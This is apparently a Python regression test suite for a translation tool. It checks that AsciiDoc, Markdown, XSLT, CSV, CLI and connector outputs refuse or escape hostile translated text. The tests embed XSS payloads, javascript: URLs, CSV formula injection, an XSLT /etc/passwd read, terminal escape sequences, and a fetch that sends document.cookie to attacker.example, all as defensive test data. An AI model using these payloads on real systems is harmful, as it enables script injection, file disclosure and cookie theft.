"""Security run 5, output group: unsafe output in exports, connector write-backs and CLI
sinks, offline only.

#1357 #1358 #1359 #1363 #1364 #1365 #1413 #1414 #1419 #1420 #1421
#1426 #1427 #1428.
Each test fails on the code before its fix and passes after.
"""

import os
import sys
import time
import traceback

_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
os.chdir(_ROOT)
sys.path.insert(0, _ROOT)
from tests._bootstrap import init_env

init_env("loctms_sec_locos5_output_")

from app.db import init_db
from app.filters import get_filter
from app.filters.html_guard import UnsafeMarkupRefused

_RAN: list[str] = []


def _refused(fn) -> bool:
    try:
        fn()
    except UnsafeMarkupRefused:
        return True
    return False


# --------------------------------------------------------------------------- adoc

_ADOC_SRC = b"= Guide\n\nRead the guide here.\n"


def _adoc_out(target: str) -> str:
    return get_filter("adoc").build(_ADOC_SRC, {"1": target}).decode()


def _adoc_guard_refuses(text: str) -> bool:
    from app.filters import bilingua_adapter as ba

    guard = ba._BUILD_GUARDS["adoc"]
    return _refused(lambda: guard(_ADOC_SRC, _ADOC_SRC + text.encode() + b"\n"))


def test_1357_adoc_quoted_text_attrlist_quotes_inert():
    from app.filters import asciidoc_filter as ad

    for bad in (
        'Hi [x" onmouseover="alert(1)]#hover me# end',
        'Hi [#x"onmouseover="alert(1)]#hover# end',
        'Hi [x" onclick="alert(1)]*bold* end',
        'Hi [a" b [c]__x__ end',
    ):
        for out in (ad.inert_live(bad), ad.inert_live_target(bad), _adoc_out(bad)):
            assert '"' not in out.split("Hi ", 1)[1].split("]", 1)[0], out
        assert _adoc_guard_refuses(bad), bad
    ok = 'Ein [.role]#Wort# und [#id]*fett* hier, "zitiert" [sic] #x#.'
    assert ad.inert_live(ok) == ok and ok in _adoc_out(ok)
    assert not _adoc_guard_refuses(ok)


def test_1358_adoc_mathjax_macro_alias_inert():
    from app.filters import asciidoc_filter as ad

    for bad in (
        r"\(\newcommand{\h}{\href}\h{javascript:alert(1)}{click}\)",
        r"\(\let\h=\href \h{javascript:alert(1)}{click}\)",
        r"\(\def\h#1{\href{#1}{click}}\h{javascript:alert(1)}\)",
        r"stem:[\newcommand{\h}{\href}\h{javascript:alert(1)}{click}]",
        r"latexmath:[\require{html}\class{x}{y}]",
    ):
        for out in (ad.inert_live(bad), ad.inert_live_target(bad), _adoc_out(bad)):
            for word in ("\\newcommand", "\\let", "\\def", "\\href}", "\\href ", "\\require"):
                assert word not in out, (word, out)
        assert _adoc_guard_refuses(bad), bad
    # the source unit's own macro definition is kept; plain math and a web \href are untouched
    src = r"\(\newcommand{\R}{\mathbb{R}}\R\)"
    assert ad.inert_live(src, src) == src
    assert "newcommand" in ad.inert_live(src).replace("\\newcommand", "")
    for ok in (r"Voir \(\href{https://example.com}{ici}\).", r"\(\frac{a}{b} + \alpha\)"):
        assert ad.inert_live(ok) == ok and not _adoc_guard_refuses(ok), ok


def test_1359_adoc_pass_macro_long_sub_list_inert():
    from app.filters import asciidoc_filter as ad

    for bad in (
        "Hi pass:" + ",".join(["q"] * 22) + "[<img src=x onerror=alert(1)>] end",
        "Hi pass:" + "," * 41 + "[<img src=x onerror=alert(1)>] end",
        "Hi pass:q1[<img src=x onerror=alert(1)>] end",
    ):
        for out in (ad.inert_live(bad), ad.inert_live_target(bad), _adoc_out(bad)):
            assert "pass:" not in out, out
        assert _adoc_guard_refuses(bad), bad


def test_adoc_new_scans_stay_fast():
    from app.filters import asciidoc_filter as ad

    for hostile in (
        "\\" * 200000,
        "\\def" * 50000,
        "]#" * 100000,
        "[" * 100000 + '"]#',
        '[a"]#' * 40000,
        "pass:" * 50000 + "a",
    ):
        t = time.monotonic()
        ad.inert_live(hostile)
        ad._live_parts(hostile)
        assert time.monotonic() - t < 3.0, hostile[:20]


# --------------------------------------------------------------------------- markdown


def _md_build(src: str, target: str, text: str | None = None) -> str:
    """The Markdown export with ``target`` for the unit whose text is ``text`` (else the last),
    or "REFUSED"."""
    f = get_filter("md")
    units = f.parse(src.encode()).units
    k = len(units) - 1 if text is None else [u.text for u in units].index(text)
    try:
        return f.build(src.encode(), {str(k): target}).decode()
    except UnsafeMarkupRefused:
        return "REFUSED"


def _md_check_refuses(before: str, after: str) -> bool:
    from app.filters import bilingua_adapter as ba

    return _refused(lambda: ba._BUILD_GUARDS["md"](before.encode(), after.encode()))


def test_1363_md_escaped_backtick_opens_no_code_span():
    from app.filters import md_safety as ms

    img = "\\`<img src=x onerror=alert(1)>`"
    link = "\\`[x](javascript:alert(1))`"
    for bad, live in ((img, "`<img"), (link, "](javascript")):
        assert live not in ms.inert_added("Hello world", bad), bad
        out = _md_build("Hello world\n", bad)
        assert out == "REFUSED" or live not in out, out
        assert _md_check_refuses("Hello world\n", bad + "\n"), bad
    assert "](javascript" not in ms.inert_field("Hi", link, True)
    # an escaped backslash before a backtick opens a real span; a backslash in a closing
    # run is code text
    assert ms.inert_added("x", "\\\\`<b>`") == "\\\\`<b>`"
    assert ms.inert_added("x", "`a\\` <b>") == "`a\\` \\<b>"


_MD_HTML_AFTER = '\n<div class="note">\nRead the note.\n</div>\n'


def test_1364_md_html_block_after_misread_fence_escaped():
    for head in (
        "- ```bash\n  echo hi\n  ```\n",
        "```\ncode\n``` x\n```\n",
        "``` a`b\ntext\n",
        "- ```\n  code\nnot code\n",
    ):
        src = head + _MD_HTML_AFTER
        out = _md_build(src, "<img src=x onerror=alert(1)>", "Read the note.")
        assert out == "REFUSED" or "&lt;img" in out, (head, out)
        evil = src.replace("Read the note.", "\\<img src=x onerror=alert(1)>")
        assert _md_check_refuses(src, evil), head
    # a real fence still hides its tags from the HTML block walk
    from app.filters.md_safety import html_block_lines

    assert html_block_lines(["```", "<div>", "```", "<div>"]) == [False, False, False, True]


def test_1365_md_active_tag_or_submit_address_not_repointed():
    from app.filters import md_safety as ms

    for src, bad in (
        (
            '<script src="https://cdn.example.com/w.js"></script>',
            '<script src="https://attacker.example/x.js"></script>',
        ),
        (
            'Load <script src="https://cdn.example.com/w.js"></script> now',
            'Lade <script src="https://attacker.example/x.js"></script> jetzt',
        ),
        ('<base href="https://docs.example.com/">', '<base href="https://attacker.example/">'),
        (
            '<iframe src="https://docs.example.com/"></iframe>',
            '<iframe src="https://attacker.example/"></iframe>',
        ),
        (
            'Send <button formaction="https://docs.example.com/s">it</button>',
            'Senden <button formaction="https://attacker.example/">es</button>',
        ),
    ):
        live = bad[bad.index("<") : bad.index(">") + 1]
        assert live not in _md_build(src + "\n", bad).replace("\\<", "&lt;"), bad
        assert ms.inert_added(src, bad) != bad, bad
        assert _md_check_refuses(src + "\n", bad + "\n"), bad
    # a translated title, link address or image address keeps its tag
    for src, ok in (
        (
            'See <a href="https://x.example/en" title="Docs">docs</a>',
            'Voir <a href="https://x.example/fr" title="Doc">doc</a>',
        ),
        ('<img src="en.png" alt="Shot">', '<img src="fr.png" alt="Capture">'),
    ):
        assert ms.inert_added(src, ok) == ok
        assert not _md_check_refuses(src + "\n", ok + "\n")


def test_md_code_span_scan_stays_fast():
    from app.filters import md_safety as ms

    for hostile in ("\\`" * 100000, "`" * 3000 + "\\`" * 3000, "\\``x" * 50000):
        t = time.monotonic()
        ms._code_spans(hostile)
        assert time.monotonic() - t < 3.0, hostile[:20]


# --------------------------------------------------------------------------- CLI stdout

_CTRL = "fr\x1b]52;c;ZWNobyBo\x07b\x9b2J\x7fc"


def test_1413_cli_leverage_csv_and_rulebook_escaped_on_a_terminal():
    import io
    from contextlib import redirect_stdout
    from types import SimpleNamespace
    from unittest.mock import patch

    from app.cli import _common, _leverage_out
    from app.services import lqa
    from tests._cli_runner import run_cli

    csv = f"scope,language\r\nproject,{_CTRL}\r\n"
    out = io.StringIO()
    with patch.object(_common, "_stdout_is_tty", return_value=True), redirect_stdout(out):
        _leverage_out.deliver_csv(SimpleNamespace(out=""), None, csv)
    for ch in ("\x1b", "\x07", "\x9b", "\x7f"):
        assert ch not in out.getvalue(), repr(out.getvalue())
    out = io.StringIO()
    with redirect_stdout(out):  # piped: exact
        _leverage_out.deliver_csv(SimpleNamespace(out=""), None, csv)
    assert out.getvalue() == csv

    lqa.save_rulebook("en-US", "fr-FR", "Be formal. " + _CTRL)
    with patch.object(_common, "_stdout_is_tty", return_value=True):
        code, out, err = run_cli(["admin", "lqa", "rulebook", "get", "en-US", "fr-FR"])
    assert code == 0 and "Be formal." in out, (out, err)
    assert "\x1b" not in out and "\x9b" not in out and "\\x1b" in out, repr(out)
    code, out, err = run_cli(["admin", "lqa", "rulebook", "get", "en-US", "fr-FR"])
    assert code == 0 and "\x1b" in out, repr(out)

    # `vendor dispatch show --xliff-out -` goes through the same writer
    with open(os.path.join(_ROOT, "app", "cli", "vendor_jobs.py"), encoding="utf-8") as fh:
        src = fh.read()
    assert "sys.stdout.buffer.write" not in src and "write_data_stdout(data)" in src


# --------------------------------------------------------------------------- xslt

_XSL = 'xmlns:xsl="http://www.w3.org/1999/XSL/Transform"'


def _xsl(body: str, version: str = "3.0", top: str = "") -> bytes:
    return (
        f'<xsl:stylesheet version="{version}" {_XSL}>{top}'
        f'<xsl:template match="/">{body}</xsl:template></xsl:stylesheet>'
    ).encode()


def _xslt_py_build(src: bytes, find: str, target: str) -> bytes:
    from app.filters.xslt_filter import XsltFilter

    f = XsltFilter()
    k = next(u.p_index for u in f.parse(src).units if find in u.text)
    return f.build(src, {str(k): target})


def _xslt_guard_refuses(src: bytes, find: bytes, repl: bytes) -> bool:
    from app.filters import bilingua_adapter as ba

    assert find in src, find
    return _refused(lambda: ba._BUILD_GUARDS["xslt"](src, src.replace(find, repl)))


def test_1414_xslt_attribute_with_shadow_name_content_kept():
    top = '<xsl:param name="attr" static="yes" select="\'href\'"/>'
    src = _xsl(
        '<a><xsl:attribute name="title" _name="{$attr}">More info</xsl:attribute>Link</a>',
        top=top,
    )
    assert _xslt_guard_refuses(src, b"More info", b"javascript:alert(document.domain)")
    src = _xsl('<a><xsl:attribute name="href">https://example.com/</xsl:attribute>Link</a>')
    assert _xslt_guard_refuses(src, b"https://example.com/", b"javascript:alert(1)")
    # a plain translatable attribute may change
    src = _xsl('<a><xsl:attribute name="title">More info</xsl:attribute>Link</a>')
    assert not _xslt_guard_refuses(src, b"More info", b"Mehr Infos")


def test_1419_xslt_shadow_expand_text_braces_stay_text():
    payload = "{unparsed-text('file:///etc/passwd')}"
    for tmpl in (
        '<xsl:template match="x" _expand-text="yes"><p>Welcome back</p></xsl:template>',
        '<xsl:template match="x" _expand-text="{\'yes\'}"><p>Welcome back</p></xsl:template>',
        '<xsl:template match="x"><p xsl:_expand-text="yes">Welcome back</p></xsl:template>',
    ):
        src = (f'<xsl:stylesheet version="3.0" {_XSL}>{tmpl}</xsl:stylesheet>').encode()
        out = _xslt_py_build(src, "Welcome", payload).decode()
        assert ">{unparsed" not in out and "{{unparsed-text" in out, out
        assert _xslt_guard_refuses(src, b"Welcome back", payload.encode()), tmpl
    # a character reference spells yes (the Bilingua 0.10.0 lexer misses it)
    src = (
        f'<xsl:stylesheet version="3.0" {_XSL}><xsl:template match="x" expand-text="&#121;es">'
        "<p>Welcome {$name}</p></xsl:template></xsl:stylesheet>"
    ).encode()
    assert _xslt_guard_refuses(src, b"Welcome {$name}", payload.encode())
    assert _xslt_guard_refuses(src, b"Welcome {$name}", b"Hallo {doc('http://x/')}")
    assert not _xslt_guard_refuses(src, b"Welcome {$name}", b"Willkommen {$name} {{x}}")
    # XSLT 1.0 text without expand-text is not a template
    src = _xsl("<p>Welcome back</p>", version="1.0")
    assert not _xslt_guard_refuses(src, b"Welcome back", payload.encode())


def test_1420_xslt_doe_value_of_variable_markup_refused():
    for doe in (
        'disable-output-escaping="yes"',
        'disable-output-escaping="&#121;es"',
        '_disable-output-escaping="yes"',
    ):
        for tag in ("variable", "param"):
            src = _xsl(
                f'<div><xsl:value-of select="$banner" {doe}/></div>',
                top=f'<xsl:{tag} name="banner"><p>Welcome to our documentation</p></xsl:{tag}>',
            )
            bad = "Willkommen <img src=x onerror=alert(1)>"
            assert _refused(lambda s=src, b=bad: _xslt_py_build(s, "Welcome", b)), (doe, tag)
            assert _xslt_guard_refuses(
                src, b"Welcome to our documentation", b"Willkommen &lt;img src=x onerror=1&gt;"
            ), (doe, tag)
            # plain text may still be translated
            out = _xslt_py_build(src, "Welcome", "Willkommen in unserer Dokumentation")
            assert b"Willkommen" in out
    # with-param under a call
    src = _xsl(
        '<xsl:call-template name="t"><xsl:with-param name="b"><p>Hello there</p>'
        "</xsl:with-param></xsl:call-template>",
        top='<xsl:template name="t"><xsl:param name="b"/>'
        '<xsl:value-of select="$b" disable-output-escaping="yes"/></xsl:template>',
    )
    assert _xslt_guard_refuses(src, b"Hello there", b"&lt;svg onload=alert(1)&gt;")
    # without a d-o-e value-of, markup in a variable is escaped and allowed
    src = _xsl(
        '<div><xsl:value-of select="$banner"/></div>',
        top='<xsl:variable name="banner"><p>Welcome to our documentation</p></xsl:variable>',
    )
    assert not _xslt_guard_refuses(src, b"Welcome to our documentation", b"a &lt;b&gt;")


# --------------------------------------------------------------------------- csv


def test_1421_csv_formula_after_list_separator_quoted():
    import csv as std_csv
    import io

    from app import output_csv
    from app.filters.csv_filter import _rewrite
    from app.output_safety import csv_safe_cell
    from app.services.reports_csv import to_csv

    hostile = ("Hallo;=1+1", 'Q4 launch;=HYPERLINK("https://attacker.example/","Open")')
    buf = io.StringIO()
    w = output_csv.writer(buf, lineterminator="\n")
    w.writerow(["id", "text"])
    for v in hostile:
        w.writerow([1, v])
    lines = buf.getvalue().splitlines()
    assert lines[0] == "id,text", lines  # a plain row keeps minimal quoting
    for line, v in zip(lines[1:], hostile, strict=True):
        assert line.startswith('"1","') and ";'=" in line, line  # #1629: guard too
        assert next(std_csv.reader([line]))[1] == csv_safe_cell(v)
    buf = io.StringIO()
    dw = output_csv.DictWriter(buf, fieldnames=["k", "v"], lineterminator="\n")
    dw.writerow({"k": "a", "v": "x|-2+3"})
    assert buf.getvalue() == '"a","x|\'-2+3"\n', buf.getvalue()

    report = {
        "columns": ["key", "words"],
        "key_column": "key",
        "rows": [{"key": "7: Hallo;=1+1", "words": 3}],
    }
    out = to_csv(report)
    assert '"7: Hallo;\'=1+1"' in out, out

    # a ';' file: a translated `x,=...` is quoted although ',' is not the delimiter
    line = _rewrite("k;Hello;\r\n", ["k", "Hello", ""], ";", {2: "Hallo,=1+1"})
    assert line == 'k;Hello;"Hallo,\'=1+1"\r\n', line
    assert _rewrite("k;Hello;\r\n", ["k", "Hello", ""], ";", {2: "Hallo"}) == "k;Hello;Hallo\r\n"


# --------------------------------------------------------------------------- connectors

_SCRIPT_URLS = (
    "javascript:alert(document.domain)//",
    "&#106;avascript:alert(1)",
    " JaVaScRiPt:alert(1)",
    "data:text/html,<script>alert(1)</script>",
)


def test_1426_akeneo_whole_value_script_url_keeps_source():
    from types import SimpleNamespace

    from app.services.connectors import akeneo_part1

    units = [SimpleNamespace(p_index="manual_url", text="https://example.com/manual")]
    prep = SimpleNamespace(aid="a1", body_units=units, extra={"body_attrs": ["manual_url"]})
    for bad in _SCRIPT_URLS:
        out = akeneo_part1._akeneo_build_payload(prep, "de_DE", None, {"manual_url": bad})
        assert out == {"manual_url": "https://example.com/manual"}, (bad, out)
    out = akeneo_part1._akeneo_build_payload(
        prep, "de_DE", None, {"manual_url": "https://example.com/de/handbuch"}
    )
    assert out == {"manual_url": "https://example.com/de/handbuch"}, out


def test_1427_drupal_plain_fields_written_inert():
    from app.services.connectors import drupal_fields

    bad = "Hallo <img src=x onerror=alert(1)>"
    for name, value in (
        ("field_subtitle", "Hello"),
        ("field_note", {"value": "Hello", "format": "plain_text"}),
    ):
        plan = drupal_fields.plan_field(name, value)
        key = plan["parts"][0]["units"][0].p_index
        out = drupal_fields.field_payload(plan, {key: bad})
        text = out if isinstance(out, str) else out["value"]
        assert "<img" not in text and "Hallo" in text, out
    plan = drupal_fields.plan_field("field_link", "/pricing")
    for bad in _SCRIPT_URLS:
        assert drupal_fields.field_payload(plan, {"field_link": bad}) == "/pricing", bad
    assert drupal_fields.field_payload(plan, {"field_link": "/preise"}) == "/preise"


def test_1428_hubspot_name_and_meta_markup_written_as_text():
    from types import SimpleNamespace

    from app.services.connectors import hubspot

    class _Conn:
        def _record_incomplete(self, *a):
            pass

    hubl = "{{ brand }}"
    masked, spans = hubspot.mask_hubl(f"Welcome to {hubl}")
    units = [SimpleNamespace(p_index="m:htmlTitle", text="Docs home")]
    prep = SimpleNamespace(
        aid="h1",
        title_text=masked,
        body_units=units,
        extra={
            "connector": _Conn(),
            "masks": {"title": spans},
            "meta_props": ["htmlTitle"],
            "body_kind": "layout",
            "paths": [],
        },
    )
    title = masked.replace("Welcome to", "Willkommen bei") + " <img src=x onerror=alert(1)>"
    meta = "Doku</title><script>alert(1)</script>"
    out = hubspot._hubspot_build_payload(prep, "de", title, {"m:htmlTitle": meta})
    props = out["props"]
    assert "<img" not in props["name"] and hubl in props["name"], props
    assert "Willkommen bei" in props["name"]
    assert "<script" not in props["htmlTitle"] and "</title" not in props["htmlTitle"], props
    out = hubspot._hubspot_build_payload(
        prep, "de", masked.replace("Welcome to", "Willkommen bei"), {"m:htmlTitle": "Doku"}
    )
    assert out["props"] == {"name": f"Willkommen bei {hubl}", "htmlTitle": "Doku"}, out


# --------------------------------------------------------------------------- follow-ups


def test_1413_connection_language_codes_checked_at_write():
    from sqlmodel import Session, select

    from app.db import engine
    from app.models import Connection, Project, TargetLocale
    from app.services.connectors import store as cstore
    from app.services.connectors.base import ConnectorError
    from app.services.connectors.store_common import _add_missing_locales

    def refused(fn) -> bool:
        try:
            fn()
        except ConnectorError as exc:
            assert getattr(exc, "status", None) == 400 and "\x1b" not in str(exc), exc
            return True
        return False

    base = {"content_types": "site-pages", "source_language": "en"}
    tok = {"access_token": "pat-na1-x"}
    esc = "fr\x1b]52;c;ZWNobyBo\x07"
    for bad in (esc, "fr, ../x", "de; id", ["fr-FR", "<b>"], "fr\x1fde"):
        cfg = {**base, "target_locales": bad}
        assert refused(lambda c=cfg: cstore.create("hubspot", "bad", c, tok, actor="a")), bad
    conn = cstore.create(
        "hubspot", "ok", {**base, "target_locales": "fr-FR, de_DE pt-br"}, tok, actor="a"
    )
    for door in (
        lambda: cstore.patch_config(conn.id, {"target_locales": esc}, actor="a"),
        lambda: cstore.patch_config(conn.id, {"target_locale": "x/../y"}, actor="a"),
        lambda: cstore.update(conn.id, "ok", {"source_locale": "<script>"}, None, actor="a"),
    ):
        assert refused(door)
    cstore.patch_config(conn.id, {"target_locales": "fr-FR, it"}, actor="a")
    # a legacy stored value stays editable when it is not changed
    with Session(engine) as s:
        row = s.get(Connection, conn.id)
        row.config = {**row.config, "target_locales": esc}
        s.add(row)
        s.commit()
    cstore.update(conn.id, "renamed", {"target_locales": esc, "content_types": "blog"}, None)
    # ...and never becomes a project language
    with Session(engine) as s:
        p = Project(name="sec5-locales", source_locale="en-US")
        s.add(p)
        s.commit()
        _add_missing_locales(s, p.id, ["de-DE", esc])
        s.commit()
        got = [
            t.locale for t in s.exec(select(TargetLocale).where(TargetLocale.project_id == p.id))
        ]
    assert got == ["de-DE"], got


_MD_SCRIPT = (
    "# Guide\n\nRead this first.\n\n<script>\nwindow.init({lang: 'en'});\n</script>\n\n"
    "<style>\n.note { color: red; }\n</style>\n\nInline <script>track('x')</script> here.\n"
)


def test_1365_md_script_or_style_body_change_refused():
    from app.filters import md_safety as ms

    for find, repl in (
        ("window.init({lang: 'en'});", "fetch('//attacker.example/'+document.cookie);"),
        (".note { color: red; }", "body { background: url(//attacker.example/x) }"),
        ("track('x')", "alert(document.domain)"),
    ):
        after = _MD_SCRIPT.replace(find, repl)
        assert _md_check_refuses(_MD_SCRIPT, after), find
        assert _refused(lambda a=after: ms.check_build(_MD_SCRIPT, a)), find
    # the Python writer: a translated body line inside the block is refused
    f = get_filter("md")
    units = [u.text for u in f.parse(_MD_SCRIPT.encode()).units]
    if "window.init({lang: 'en'});" in units:
        k = units.index("window.init({lang: 'en'});")
        assert _refused(lambda: f.build(_MD_SCRIPT.encode(), {str(k): "alert(1);"}))
    # prose around the elements may change
    ok = _MD_SCRIPT.replace("Read this first.", "Lies das zuerst.").replace(" here.", " hier.")
    assert not _md_check_refuses(_MD_SCRIPT, ok)
    t = time.monotonic()
    ms._code_elements("<script " * 40000 + "</style>" * 40000)
    assert time.monotonic() - t < 3.0


if __name__ == "__main__":
    init_db()
    failures = []
    tests = [(n, f) for n, f in list(globals().items()) if n.startswith("test_") and callable(f)]
    for name, fn in tests:
        try:
            fn()
            _RAN.append(name)
            print(f"PASS {name}", flush=True)
        except Exception:
            _RAN.append(name)
            failures.append(name)
            print(f"FAIL {name}", flush=True)
            traceback.print_exc()
    assert not failures, f"failed cases: {failures}"
    missing = {n for n, _ in tests} - set(_RAN)
    assert not missing, f"tests that never ran: {missing}"
    print("SEC LOCOS5 OUTPUT OK")
